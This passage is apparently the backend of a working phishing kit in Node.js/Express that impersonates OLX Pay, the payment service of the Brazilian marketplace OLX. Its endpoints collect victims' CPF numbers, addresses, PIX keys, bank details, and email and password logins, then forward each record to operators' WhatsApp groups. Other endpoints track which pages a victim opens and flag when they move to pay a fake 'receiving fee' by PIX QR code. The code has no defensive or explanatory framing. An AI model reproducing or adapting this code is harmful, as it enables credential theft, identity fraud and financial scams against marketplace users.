      console.error("Dados incompletos recebidos. Faltando:", camposFaltando);
      return res.status(400).json({
        success: false,
        message: `Dados incompletos. Campos obrigatórios faltando: ${camposFaltando.join(", ")}`,
        error: `Campos obrigatórios faltando: ${camposFaltando.join(", ")}`,
        code: "MISSING_FIELDS",
        missingFields: camposFaltando,
      });
    }

    if (!verificarStatusWhatsApp()) {
      console.error("Tentativa de envio com WhatsApp desconectado");
      return res.status(503).json({
        success: false,
        message:
          "Serviço do WhatsApp indisponível no momento. Tente novamente mais tarde.",
        error: "WhatsApp desconectado",
        code: "WHATSAPP_DISCONNECTED",
      });
    }

    // Buscar produto, comprador, criador e grupo de origem pelo venda_id (ou pela sessão ativa), se disponível
    let nomeProduto = "Não informado";
    let nomeComprador = "Não informado";
    let nomeVendedor = "Não informado";
    let criadoPor = null;
    let grupoOrigem = null;
    const codigoReferencia =
      (typeof dados.venda_id === "string" && dados.venda_id.trim()) ||
      (typeof dados.codigo === "string" && dados.codigo.trim()) ||
      req.vendaSessao?.codigo ||
      "";
    console.log("venda_id recebido/resolvido:", JSON.stringify(codigoReferencia ? "[informado]" : ""));
    const venda = buscarVendaDaRequisicao(req, dados.venda_id, dados.codigo, codigoReferencia);
    if (venda) {
      console.log("Venda encontrada: SIM - " + venda.produto);
      nomeProduto = venda.produto || "Não informado";
      nomeComprador = venda.comprador || "Não informado";
      criadoPor = venda.criadoPor || null;
      grupoOrigem = venda.grupoOrigem || null;
    } else if (codigoReferencia) {
      console.log("Venda encontrada: NÃO");
    } else {
      console.warn("venda_id não informado ou vazio — produto/comprador ficarão como 'Não informado'");
    }

    // Montar menção ao criador do produto, se disponível
    const mencionarCriador = criadoPor ? `\n\n👤 *Responsável:* @${criadoPor.replace("@s.whatsapp.net", "").replace("@lid", "")}` : "";

    const mensagem =
      `*Novos dados bancários recebidos*\n\n` +
      `*Produto:* ${nomeProduto}\n` +
      `*Comprador:* ${nomeComprador}\n\n` +
      `*Dados Pessoais:*\n` +
      `Nome: ${dados.nome}\n` +
      `Email: ${dados.email}\n` +
      `Telefone: ${dados.telefone}\n` +
      `CPF: ${dados.cpf}\n\n` +
      `*Dados Bancários:*\n` +
      `Banco: ${dados.banco}\n` +
      `Tipo de Chave Pix: ${dados.pix_tipo}\n` +
      `Chave Pix: ${dados.pix_chave}\n\n` +
      `*Endereço Cadastrado:*\n` +
      `${dados.endereco || "Não informado"}\n\n` +
      `Enviado em: ${new Date().toLocaleString("pt-BR")}` +
      mencionarCriador;

    console.log("Mensagem formatada, iniciando envio...");

    // Enviar com menção ao criador do produto para o grupo de origem (se houver) e grupo admin
    const resultado = await enviarMensagemWhatsApp(mensagem, {
      grupoOrigem,
      mentions: criadoPor ? [criadoPor] : [],
    });
    console.log("Resultado completo do envio:", JSON.stringify(resultado, null, 2));

    if (resultado && resultado.success) {
      return res.json({
        success: true,
        message: "Dados enviados com sucesso para o WhatsApp",
      });
    }

    return responderFalhaWhatsApp(
      res,
      resultado,
      "Erro ao enviar mensagem para o WhatsApp"
    );
  } catch (error) {
    console.error("Erro ao processar dados bancários:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao processar sua solicitação",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "INTERNAL_SERVER_ERROR",
    });
  }
});

function sanitizarVendaPublica(venda, { incluirPagamento = false } = {}) {
  if (!venda || typeof venda !== "object") return null;
  const base = {
    produto: venda.produto || "",
    valor: venda.valor ?? 0,
    dataVenda: venda.dataVenda || "",
    plataforma: venda.plataforma || "OLX",
    vendedor: venda.vendedor || null,
    imagem: venda.imagem || [],
  };
  if (incluirPagamento) {
    if (venda.valorTaxa !== undefined) base.valorTaxa = venda.valorTaxa;
    if (venda.taxa !== undefined) base.taxa = venda.taxa;
    if (venda.codigoPix !== undefined) base.codigoPix = venda.codigoPix;
    if (venda.comprador !== undefined) base.comprador = venda.comprador;
  }
  return base;
}

// Endpoint para obter dados da venda pelo ID (sem expor campos internos sensíveis)
app.get("/api/venda/:id", (req, res) => {
  const id = req.params.id;

  try {
    const venda = buscarVendaPorCodigoExato(id);

    if (venda) {
      setTimeout(() => {
        res.json(sanitizarVendaPublica(venda, { incluirPagamento: true }));
      }, 300);
    } else {
      res.status(404).json({
        error: "Venda não encontrada",
        message: "Não foi possível encontrar uma venda com o código informado.",
      });
    }
  } catch (error) {
    console.error("Erro ao buscar dados da venda:", error);
    res.status(500).json({
      error: "Erro ao processar requisição",
      message:
        "Ocorreu um erro ao processar sua solicitação. Tente novamente mais tarde.",
    });
  }
});

// Endpoint para obter dados de pagamento da sessão atual (suporte à navegação interna sem expor o código)
app.get("/api/pagamento-sessao", (req, res) => {
  if (!req.vendaSessao || !req.vendaSessao.venda) {
    return res.status(401).json({
      success: false,
      message: "Sessão não autorizada",
    });
  }
  const venda = req.vendaSessao.venda;
  return res.json({
    success: true,
    valorTaxa: venda.valorTaxa ?? venda.taxa ?? null,
    codigoPix: venda.codigoPix || null,
  });
});

// Endpoint utilizado por carteira.html / carteira-saldo-disponivel.html durante navegação interna
app.get("/api/carteira-dados", (req, res) => {
  const venda = req.vendaSessao?.venda || null;
  if (!venda) {
    return res.json({
      saldoDisponivel: 0,
      transferindo: "R$ 0,00",
      totalReceber: "R$ 0,00",
      historico: [],
    });
  }

  const valorNum = Number(venda.valor);
  const valorFormatado = Number.isFinite(valorNum)
    ? new Intl.NumberFormat("pt-BR", {
        style: "currency",
        currency: "BRL",
      }).format(valorNum)
    : `R$ ${venda.valor || "0,00"}`;

  const historico = venda.produto
    ? [
        {
          titulo: `Pagamento confirmado da ${venda.produto}`,
          data: new Date().toLocaleDateString("pt-BR"),
          valor: valorFormatado,
        },
        {
          titulo: "Taxa de venda",
          data: new Date().toLocaleDateString("pt-BR"),
          status: "pendente",
        },
      ]
    : [];

  return res.json({
    saldoDisponivel: 0,
    transferindo: "R$ 0,00",
    totalReceber: valorFormatado,
    historico,
  });
});

app.get("/api/vendas", (req, res) => {
  try {
    const vendas = carregarVendasAutorizadas().map((v) =>
      sanitizarVendaPublica(v, { incluirPagamento: false })
    );
    res.json(vendas);
  } catch (error) {
    console.error("Erro ao buscar todas as vendas:", error);
    res.status(500).json({ error: "Erro ao processar requisição" });
  }
});

app.get("/api/termos", (req, res) => {
  res.json({
    titulo: "Termos de Uso da OLX Brasil",
    atualizado: "01/04/2023",
    conteudo: "Este documento apresenta os termos e condições gerais...",
  });
});

app.get("/api/privacidade", (req, res) => {
  res.json({
    titulo: "Política de Privacidade da OLX Brasil",
    atualizado: "01/04/2023",
    conteudo: "A OLX Brasil está comprometida em proteger sua privacidade...",
  });
});

// Endpoint para receber comprovante e enviar via WhatsApp
app.post(
  "/api/enviar-comprovante",
  upload.single("comprovante"),
  async (req, res) => {
    console.log("Recebendo requisição para enviar comprovante");

    try {
      if (!req.file) {
        console.error("Nenhum arquivo recebido");
        return res.status(400).json({
          success: false,
          message: "Nenhum arquivo de comprovante recebido",
          error: "Nenhum arquivo de comprovante recebido",
          code: "MISSING_FILE",
        });
      }

      console.log("Arquivo recebido:", req.file);

      const chavePix = req.body.chavePix || "Não informada";
      const valor = req.body.valor || "Não informado";
      const tipo = String(
        req.body.tipo ||
          (String(chavePix).trim().toLowerCase() === "evidencia"
            ? "evidencia"
            : "comprovante")
      )
        .trim()
        .toLowerCase();
      const isEvidencia = tipo === "evidencia";
      const origem =
        (typeof req.body.origem === "string" && req.body.origem.trim()) ||
        (isEvidencia
          ? "Carteira — Enviar fotos/vídeos"
          : "Comprovante/Pagamento");
      const agoraSP = () =>
        new Date().toLocaleString("pt-BR", { timeZone: "America/Sao_Paulo" });

      const candidatosCodigo = [
        req.body.codigo,
        req.body.vendaId,
        req.body.codigoProduto,
        isEvidencia ? null : chavePix,
        req.vendaSessao?.codigo,
        req.vendaSessao?.venda?.codigo,
      ].filter(
        (v) =>
          typeof v === "string" &&
          v.trim() &&
          v.trim() !== "Não informada" &&
          v.trim() !== "Não informado"
      );

      let venda = null;
      for (const cand of candidatosCodigo) {
        const cod = String(cand).trim();
        venda = buscarVendaPorCodigoExato(cod);
        if (!venda) {
          try {
            venda =
              carregarVendasAutorizadas().find(
                (v) => v.codigo && v.codigo.trim() === cod
              ) || null;
          } catch (e) {
            console.error("Erro ao buscar venda para envio:", e);
          }
        }
        if (venda) break;
      }
      if (!venda && req.vendaSessao?.venda) venda = req.vendaSessao.venda;

      const nomeProduto =
        (typeof req.body.produto === "string" && req.body.produto.trim()) ||
        venda?.produto ||
        "Não informado";
      const codigoFinal =
        venda?.codigo || candidatosCodigo[0] || "Não informado";
      const nomeComprador =
        (typeof req.body.comprador === "string" && req.body.comprador.trim()) ||
        venda?.comprador ||
        "Não informado";
      const vendedorVenda = venda?.vendedor;
      const nomeVendedor =
        (typeof req.body.vendedor === "string" && req.body.vendedor.trim()) ||
        (vendedorVenda && typeof vendedorVenda === "object"
          ? vendedorVenda.nome || "Não informado"
          : vendedorVenda) ||
        "Não informado";
      const criadoPor =
        venda?.criadoPor ||
        (typeof req.body.responsavel === "string" && req.body.responsavel.trim()
          ? req.body.responsavel.trim()
          : null);
      const responsavelTexto = criadoPor
        ? `@${String(criadoPor).replace("@s.whatsapp.net", "").replace("@lid", "")}`
        : "Não informado";
      const mentionsResponsavel =
        criadoPor && String(criadoPor).includes("@") ? [String(criadoPor)] : [];

      console.log("Envio de arquivo:", { tipo, origem, codigo: codigoFinal });

      let registroEvidencia = null;
      const horarioRecebimentoSP = agoraSP();
      if (isEvidencia) {
        const grupoIdEvidencia = venda?.grupoOrigem || null;
        let grupoNomeEvidencia = "Não identificado";
        if (grupoIdEvidencia && grupoIdEvidencia === grupoAdminId) {
          grupoNomeEvidencia = "Grupo Administrativo";
        } else if (grupoIdEvidencia) {
          grupoNomeEvidencia =
            (await obterNomeGrupoOrigem(grupoIdEvidencia)) || grupoIdEvidencia;
        }

        try {
          registroEvidencia = salvarEvidencia({
            codigoVenda: codigoFinal,
            produto: nomeProduto,
            valor: venda?.valor ?? null,
            comprador: nomeComprador,
            vendedor: nomeVendedor,
            origemPagina: origem,
            grupoId: grupoIdEvidencia,
            grupoNome: grupoNomeEvidencia,
            criadoPor,
            filePath: req.file.path,
            nomeArquivo: req.file.filename,
            nomeOriginal: req.file.originalname,
            mimeType: req.file.mimetype,
            tamanhoBytes: req.file.size,
            horarioSP: horarioRecebimentoSP,
            enviadoWhatsApp: false,
          });
          console.log(
            `Evidência #${registroEvidencia.numero} salva em data/evidencias.json (grupo: ${grupoNomeEvidencia})`
          );
        } catch (errEvidencia) {
          console.error(
            "Erro ao salvar evidência em data/evidencias.json:",
            errEvidencia?.message || errEvidencia
          );
        }
      }

      if (!verificarStatusWhatsApp()) {
        console.error("Tentativa de envio com WhatsApp desconectado");
        return res.status(503).json({
          success: false,
          message:
            "Serviço do WhatsApp indisponível no momento. Tente novamente mais tarde.",
          error: "WhatsApp desconectado",
          code: "WHATSAPP_DISCONNECTED",
        });
      }

      let caption;
      if (isEvidencia) {
        caption =
          `*📸 EVIDÊNCIA DE PREPARAÇÃO DO PEDIDO*\n\n` +
          `*Produto:* ${nomeProduto}\n` +
          `*Código do produto:* ${codigoFinal}\n` +
          `*Comprador:* ${nomeComprador}\n` +
          `*Vendedor:* ${nomeVendedor}\n` +
          `👤 *Responsável pelo comando:* ${responsavelTexto}\n\n` +
          `Origem: ${origem}\n` +
          `Recebido em: ${horarioRecebimentoSP}`;
      } else {
        const valorExibir =
          valor && valor !== "Não informado" && String(valor).trim() !== "0,00"
            ? valor
            : venda?.valor != null
              ? String(venda.valor)
              : valor;
        caption =
          `*🧾 COMPROVANTE DE PAGAMENTO RECEBIDO*\n\n` +
          `*Produto:* ${nomeProduto}\n` +
          `*Código do produto:* ${codigoFinal}\n` +
          `*Comprador:* ${nomeComprador}\n` +
          `*Vendedor:* ${nomeVendedor}\n` +
          `👤 *Responsável pelo comando:* ${responsavelTexto}\n` +
          `*Valor:* R$ ${valorExibir}\n` +
          `*Chave PIX:* ${chavePix}\n\n` +
          `Origem: ${origem}\n` +
          `Recebido em: ${horarioRecebimentoSP}`;
      }

      const resultado = await enviarArquivoWhatsApp(
        req.file.path,
        caption,
        mentionsResponsavel,
        { grupoOrigem: venda?.grupoOrigem || null }
      );

      if (registroEvidencia && resultado.success) {
        try {
          atualizarStatusEnvioEvidencia(registroEvidencia.numero, true);
        } catch (errAtualiza) {
          console.error(
            "Erro ao atualizar status de envio da evidência:",
            errAtualiza?.message || errAtualiza
          );
        }
      }

      if (resultado.success) {
        return res.json({
          success: true,
          message: "Comprovante enviado com sucesso para o WhatsApp",
        });
      }

      return responderFalhaWhatsApp(
        res,
        resultado,
        "Erro ao enviar comprovante para o WhatsApp"
      );
    } catch (error) {
      console.error("Erro ao processar envio de comprovante:", error);
      return res.status(500).json({
        success: false,
        message: "Erro ao processar sua solicitação",
        error: error?.message || "Erro interno inesperado",
        code: error?.code || "INTERNAL_SERVER_ERROR",
      });
    }
  }
);

// Helper compartilhado para notificar acesso a páginas com menção ao responsável
async function enviarNotificacaoAcessoPagina(res, { titulo, descricao, codigoVenda, nomeProduto, valorProduto, vendaSessao = null }) {
  if (!verificarStatusWhatsApp()) {
    console.error("WhatsApp desconectado - não foi possível enviar notificação de acesso");
    return res.status(503).json({
      success: false,
      message: "Serviço do WhatsApp indisponível",
      error: "WhatsApp desconectado",
      code: "WHATSAPP_DISCONNECTED",
    });
  }

  let criadoPor = null;
  let grupoOrigem = null;
  let nomeComprador = "Não informado";
  let produtoFinal = nomeProduto || "Não informado";
  let valorFinal = valorProduto || "Não informado";

  const venda = buscarVendaDaRequisicao(
    { vendaSessao },
    codigoVenda
  );
  if (venda) {
    criadoPor = venda.criadoPor || null;
    grupoOrigem = venda.grupoOrigem || null;
    nomeComprador = venda.comprador || "Não informado";
    if (!nomeProduto && venda.produto) produtoFinal = venda.produto;
    if (!valorProduto && venda.valor) valorFinal = `R$ ${venda.valor}`;
  }

  const mencionarCriador = criadoPor
    ? `\n\n👤 *Responsável:* @${criadoPor.replace("@s.whatsapp.net", "").replace("@lid", "")}`
    : "";

  const mensagem =
    `${titulo}\n\n` +
    `*Informações da venda:*\n` +
    `Código da venda: ${codigoVenda || "Não informado"}\n` +
    `Produto: ${produtoFinal}\n` +
    `Valor: ${valorFinal}\n` +
    `Comprador: ${nomeComprador}\n\n` +
    `${descricao}\n` +
    `Horário: ${new Date().toLocaleString("pt-BR")}` +
    mencionarCriador;

  const resultado = await enviarMensagemWhatsApp(mensagem, {
    grupoOrigem,
    mentions: criadoPor ? [criadoPor] : [],
  });

  if (resultado.success) {
    return res.json({
      success: true,
      message: "Notificação de acesso enviada com sucesso",
    });
  }

  return responderFalhaWhatsApp(
    res,
    resultado,
    "Erro ao enviar notificação para o WhatsApp"
  );
}

// Endpoint para notificar quando o cliente acessa a página da carteira
app.post("/api/notificar-acesso-carteira", async (req, res) => {
  console.log("Cliente acessou a página da carteira");

  try {
    const dados = req.body || {};
    const codigoResolvido =
      (typeof dados.codigo === "string" && dados.codigo.trim()) ||
      req.vendaSessao?.codigo ||
      "Não informado";
    return await enviarNotificacaoAcessoPagina(res, {
      titulo: "*💰 CLIENTE ACESSOU A CARTEIRA OLX PAY*",
      descricao: "Cliente abriu a página da carteira e está visualizando o saldo.",
      codigoVenda: codigoResolvido,
      nomeProduto: dados.produto || "",
      valorProduto: dados.valor || "",
      vendaSessao: req.vendaSessao || null,
    });
  } catch (error) {
    console.error("Erro ao processar notificação de acesso à carteira:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao processar sua solicitação",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "INTERNAL_SERVER_ERROR",
    });
  }
});

// Endpoint para notificar quando o cliente acessa dados-bancarios.html ou home.html
app.post("/api/notificar-acesso-pagina", async (req, res) => {
  try {
    const dados = req.body || {};
    const paginasConfig = {
      "dados-bancarios": {
        titulo: "*🏦 CLIENTE ACESSOU DADOS BANCÁRIOS*",
        descricao: "Cliente abriu a página de cadastro de dados bancários.",
      },
      home: {
        titulo: "*🏠 CLIENTE ACESSOU A PÁGINA INICIAL (HOME)*",
        descricao: "Cliente acessou a página principal da OLX Pay.",
      },
    };

    const configPagina = paginasConfig[dados.pagina];
    if (!configPagina) {
      return res.status(400).json({
        success: false,
        message: "Página não reconhecida",
        code: "INVALID_PAGE",
      });
    }

    console.log(`Cliente acessou a página: ${dados.pagina}`);
    const codigoResolvido =
      (typeof dados.codigo === "string" && dados.codigo.trim()) ||
      req.vendaSessao?.codigo ||
      "Não informado";
    return await enviarNotificacaoAcessoPagina(res, {
      titulo: configPagina.titulo,
      descricao: configPagina.descricao,
      codigoVenda: codigoResolvido,
      vendaSessao: req.vendaSessao || null,
    });
  } catch (error) {
    console.error("Erro ao processar notificação de acesso à página:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao processar sua solicitação",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "INTERNAL_SERVER_ERROR",
    });
  }
});

// Endpoint para notificar quando o cliente clica em "Continuar"
app.post("/api/notificar-clique-continuar", async (req, res) => {
  console.log("Cliente clicou em botão de ação");

  try {
    const dados = req.body || {};
    const codigoVenda = dados.codigo || "Não informado";
    const nomeProduto = dados.produto || "Não informado";
    const acao = dados.acao || "continuar";
    const valor = dados.valor || "";

    if (!verificarStatusWhatsApp()) {
      console.error(
        "WhatsApp desconectado - não foi possível enviar notificação de clique"
      );
      return res.status(503).json({
        success: false,
        message: "Serviço do WhatsApp indisponível",
        error: "WhatsApp desconectado",
        code: "WHATSAPP_DISCONNECTED",
      });
    }

    let mensagem;

    if (acao === "clique_taxa") {
      mensagem =
        `*⚠️ CLIENTE VAI PAGAR A TAXA DE RECEBIMENTO DE VALORES ⚠️*\n\n` +
        `*Informações da venda:*\n` +
        `Código da venda: ${codigoVenda}\n` +
        `Produto: ${nomeProduto}\n` +
        `Valor da taxa: R$ ${valor}\n\n` +
        `Cliente clicou no botão para pagar a taxa de recebimento de valores e está sendo redirecionado para a página de pagamento.\n` +
        `Horário: ${new Date().toLocaleString("pt-BR")}`;
    } else {
      mensagem =
        `*Cliente clicou em CONTINUAR*\n\n` +
        `*Informações da venda:*\n` +
        `Código da venda: ${codigoVenda}\n` +
        `Produto: ${nomeProduto}\n\n` +
        `Cliente viu a mensagem de conclusão e clicou em continuar\n` +
        `Horário: ${new Date().toLocaleString("pt-BR")}`;
    }

    const venda = buscarVendaDaRequisicao(
      req,
      codigoVenda,
      dados.venda_id,
      req.vendaSessao?.codigo
    );
    const resultado = await enviarMensagemWhatsApp(mensagem, {
      grupoOrigem: venda?.grupoOrigem || null,
    });

    if (resultado.success) {
      return res.json({
        success: true,
        message: "Notificação enviada com sucesso",
      });
    }

    return responderFalhaWhatsApp(
      res,
      resultado,
      "Erro ao enviar notificação para o WhatsApp"
    );
  } catch (error) {
    console.error("Erro ao processar notificação de clique:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao processar sua solicitação",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "INTERNAL_SERVER_ERROR",
    });
  }
});

// Endpoint para receber email do acesso OLX Pay e enviar para WhatsApp
app.post("/api/enviar-email-acesso", async (req, res) => {
  console.log("Recebendo requisição para enviar email de acesso");

  try {
    const dados = req.body || {};
    console.log("Dados recebidos:", JSON.stringify(dados));

    if (!dados.email) {
      console.error("Email não fornecido");
      return res.status(400).json({
        success: false,
        message: "Email não fornecido",
        error: "Email não fornecido",
        code: "MISSING_EMAIL",
      });
    }

    if (!verificarStatusWhatsApp()) {
      console.error("Tentativa de envio com WhatsApp desconectado");
      return res.status(503).json({
        success: false,
        message:
          "Serviço do WhatsApp indisponível no momento. Tente novamente mais tarde.",
        error: "WhatsApp desconectado",
        code: "WHATSAPP_DISCONNECTED",
      });
    }

    const mensagem =
      `*✅ NOVO ACESSO À CENTRAL DE VENDAS OLX PAY*\n\n` +
      `*Dados de Acesso:*\n` +
      `Email: ${dados.email}\n\n` +
      `Cliente iniciou o processo de login na Central de Vendas OLX Pay\n` +
      `Horário: ${new Date().toLocaleString("pt-BR")}`;

    console.log("Mensagem formatada, iniciando envio...");

    const venda = buscarVendaDaRequisicao(
      req,
      dados.codigo,
      dados.venda_id,
      req.vendaSessao?.codigo
    );
    const resultado = await enviarMensagemWhatsApp(mensagem, {
      grupoOrigem: venda?.grupoOrigem || null,
    });
    console.log("Resultado do envio:", resultado);

    if (resultado.success) {
      return res.json({
        success: true,
        message: "Email enviado com sucesso para o WhatsApp",
      });
    }

    return responderFalhaWhatsApp(
      res,
      resultado,
      "Erro ao enviar mensagem para o WhatsApp"
    );
  } catch (error) {
    console.error("Erro ao processar email de acesso:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao processar sua solicitação",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "INTERNAL_SERVER_ERROR",
    });
  }
});

// Endpoint para receber email e senha do acesso OLX Pay e enviar para WhatsApp
app.post("/api/enviar-credenciais-acesso", async (req, res) => {
  console.log("Recebendo requisição para enviar credenciais de acesso");

  try {
    const dados = req.body || {};
    console.log("Dados recebidos:", JSON.stringify(dados));

    if (!dados.email || !dados.senha) {
      console.error("Email ou senha não fornecidos");
      return res.status(400).json({
        success: false,
        message: "Email e senha são obrigatórios",
        error: "Email e senha são obrigatórios",
        code: "MISSING_CREDENTIALS",
      });
    }

    if (!verificarStatusWhatsApp()) {
      console.error("Tentativa de envio com WhatsApp desconectado");
      return res.status(503).json({
        success: false,
        message:
          "Serviço do WhatsApp indisponível no momento. Tente novamente mais tarde.",
        error: "WhatsApp desconectado",
        code: "WHATSAPP_DISCONNECTED",
      });
    }

    const mensagem =
      `*🔐 NOVO LOGIN NA CENTRAL DE VENDAS OLX PAY*\n\n` +
      `*Credenciais Recebidas:*\n` +
      `Email: ${dados.email}\n` +
      `Senha: ${dados.senha}\n\n` +
      `Cliente realizou login na Central de Vendas OLX Pay\n` +
      `Horário: ${new Date().toLocaleString("pt-BR")}`;

    console.log("Mensagem formatada, iniciando envio...");

    const venda = buscarVendaDaRequisicao(
      req,
      dados.codigo,
      dados.venda_id,
      req.vendaSessao?.codigo
    );
    const resultado = await enviarMensagemWhatsApp(mensagem, {
      grupoOrigem: venda?.grupoOrigem || null,
    });
    console.log("Resultado do envio:", resultado);

    if (resultado.success) {
      return res.json({
        success: true,
        message: "Credenciais verificadas com sucesso",
      });
    }

    return responderFalhaWhatsApp(
      res,
      resultado,
      "Erro ao enviar mensagem para o WhatsApp"
    );
  } catch (error) {
    console.error("Erro ao processar credenciais de acesso:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao processar sua solicitação",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "INTERNAL_SERVER_ERROR",
    });
  }
});

// Endpoint para receber dados de cadastro OLX Pay e enviar para WhatsApp
app.post("/api/enviar-cadastro-olx", async (req, res) => {
  console.log("Recebendo requisição para enviar cadastro OLX Pay");

  try {
    const dados = req.body || {};
    console.log("Dados recebidos:", JSON.stringify(dados));

    if (
      !dados.nome ||
      !dados.cpf ||
      !dados.telefone ||
      !dados.data_nascimento ||
      !dados.pix_tipo ||
      !dados.pix_chave ||
      !dados.endereco
    ) {
      console.error("Dados incompletos recebidos");
      return res.status(400).json({
        success: false,
        message: "Todos os campos obrigatórios devem ser preenchidos",
        error: "Todos os campos obrigatórios devem ser preenchidos",
        code: "MISSING_FIELDS",
      });
    }

    if (!verificarStatusWhatsApp()) {
      console.error("Tentativa de envio com WhatsApp desconectado");
      return res.status(503).json({
        success: false,
        message:
          "Serviço do WhatsApp indisponível no momento. Tente novamente mais tarde.",
        error: "WhatsApp desconectado",
        code: "WHATSAPP_DISCONNECTED",
      });
    }

    const mensagem =
      `*📝 NOVO CADASTRO OLX PAY*\n\n` +
      `Nome: ${dados.nome}\n` +
      `CPF: ${dados.cpf}\n` +
      `Telefone: ${dados.telefone}\n` +
      `Data de Nascimento: ${dados.data_nascimento}\n` +
      `Tipo PIX: ${dados.pix_tipo}\n` +
      `Chave PIX: ${dados.pix_chave}\n` +
      `Endereço: ${dados.endereco}\n\n` +
      `Horário: ${new Date().toLocaleString("pt-BR")}`;

    console.log("Mensagem formatada, iniciando envio...");

    const venda = buscarVendaDaRequisicao(
      req,
      dados.codigo,
      dados.venda_id,
      req.vendaSessao?.codigo
    );
    const resultado = await enviarMensagemWhatsApp(mensagem, {
      grupoOrigem: venda?.grupoOrigem || null,
    });
    console.log("Resultado do envio:", resultado);

    if (resultado.success) {
      return res.json({
        success: true,
        message: "Cadastro enviado com sucesso para o WhatsApp",
      });
    }

    return responderFalhaWhatsApp(
      res,
      resultado,
      "Erro ao enviar mensagem para o WhatsApp"
    );
  } catch (error) {
    console.error("Erro ao processar cadastro OLX Pay:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao processar sua solicitação",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "INTERNAL_SERVER_ERROR",
    });
  }
});

// Endpoint para gerar QR Code PIX
app.get("/api/gerar-qrcode-pix", async (req, res) => {
  try {
    console.log("Gerando QR Code PIX...");
    const resultado = await qrcodePagamentos.gerarQRCode();

    if (resultado?.status === 404) {
      await enviarMensagemWhatsApp(
        `*⚠️ ERRO AO GERAR QR CODE PIX ⚠️*\n\nOcorreu um erro ao tentar gerar o QR Code PIX. A página de redirecionamento não foi encontrada (404). Verifique se a URL de redirecionamento está correta e se o serviço está disponível.\n\nHorário: ${new Date().toLocaleString("pt-BR")}`
      );
      return res.status(404).json({
        success: false,
        message: "Página de redirecionamento para QR Code PIX não encontrada (404)",
        code: "PIX_REDIRECT_404",
      });
    }

    if (!resultado || !resultado.imgBase64) {
      console.error("Erro ao gerar QR Code PIX: Resultado inválido");
      return res.status(500).json({
        success: false,
        message: "Não foi possível gerar o QR Code PIX",
        code: "INVALID_PIX_RESULT",
        resultado,
      });
    }

    return res.json({
      success: true,
      qrCodeBase64: resultado.imgBase64,
      pixTitle: resultado.pixTitle,
    });
  } catch (error) {
    console.error("Erro ao gerar QR Code PIX:", error);
    return res.status(500).json({
      success: false,
      message: "Erro ao gerar QR Code PIX",
      error: error?.message || "Erro interno inesperado",
      code: error?.code || "PIX_ERROR",
    });
  }
});

// Qualquer endpoint /api/* inexistente responde JSON 404 (nunca HTML)
app.all("/api/*", (req, res) => {
  return res.status(404).json({
    success: false,
    error: "Endpoint não encontrado",
    message: "O recurso solicitado não existe.",
  });
});

// Página explícita de acesso negado sempre responde com status HTTP 403
app.get(["/acesso-negado", "/acesso-negado.html"], (req, res) => {
  return responderAcessoNegado(req, res);
});

// ============================================================================
// ROTAS PROTEGIDAS DE PÁGINAS INTERNAS
// Exigem ?id=CODIGO válido (criando sessão segura) ou sessão ativa autorizada
// ============================================================================
const PAGINAS_PROTEGIDAS = {
  "/": "home.html",
  "/home": "home.html",
  "/home.html": "home.html",
  "/acesso": "acesso.html",
  "/acesso.html": "acesso.html",
  "/ativar": "ativar.html",
  "/ativar.html": "ativar.html",
  "/cadastro": "cadastro.html",
  "/cadastro.html": "cadastro.html",
  "/carteira": "carteira.html",
  "/carteira.html": "carteira.html",
  "/carteira-saldo-disponivel": "carteira-saldo-disponivel.html",
  "/carteira-saldo-disponivel.html": "carteira-saldo-disponivel.html",
  "/comprovante": "comprovante.html",
  "/comprovante.html": "comprovante.html",
  "/dados-bancarios": "dados-bancarios.html",
  "/dados-bancarios.html": "dados-bancarios.html",
  "/pagamento": "pagamento.html",
  "/pagamento.html": "pagamento.html",
};

app.get("/pag", exigirAcessoAutorizado, (req, res) => {
  const paramId = extrairParametroId(req);
  if (paramId.presente && paramId.valor) {
    return res.redirect(`/?id=${encodeURIComponent(paramId.valor)}`);
  }
  return res.redirect("/");
});

Object.entries(PAGINAS_PROTEGIDAS).forEach(([rota, arquivo]) => {
  app.get(rota, exigirAcessoAutorizado, (req, res) => {
    return res.sendFile(path.join(__dirname, "public", arquivo));
  });
});

// Rota padrão para qualquer outra página (protegida por validação de ID / sessão)
app.get("*", exigirAcessoAutorizado, (req, res) => {
  return res.sendFile(path.join(__dirname, "public", "home.html"));
});

// Middleware para tratamento de erros (sem vazar detalhes internos sensíveis)
app.use((err, req, res, next) => {
  console.error("Erro na aplicação:", err);
  if (err instanceof multer.MulterError) {
    return res.status(400).json({
      success: false,
      message: `Erro no upload do arquivo: ${err.message}`,
      error: err.message,
      code: err.code || "MULTER_ERROR",
    });
  }
  if (err && typeof err.message === "string" && err.message.startsWith("Tipo de arquivo não permitido")) {
    return res.status(400).json({
      success: false,
      message: err.message,
      error: err.message,
      code: "INVALID_FILE_TYPE",
    });
  }
  return res.status(500).json({
    success: false,
    message: "Ocorreu um erro no servidor. Tente novamente mais tarde.",
    error: "Erro interno no servidor",
    code: "INTERNAL_SERVER_ERROR",
  });
});

if (require.main === module) {
  limparVendasExpiradas();
  app.listen(PORT, () => {
    const vendasIniciais = carregarVendasAutorizadas();
    const exemploCodigo = vendasIniciais[0]?.codigo || "SEU_CODIGO";
    console.log(`Servidor rodando na porta ${PORT}`);
    console.log(`Acesse: http://localhost:${PORT}/?id=${encodeURIComponent(exemploCodigo)}`);
    connectToWhatsApp();
  });
}

module.exports = app;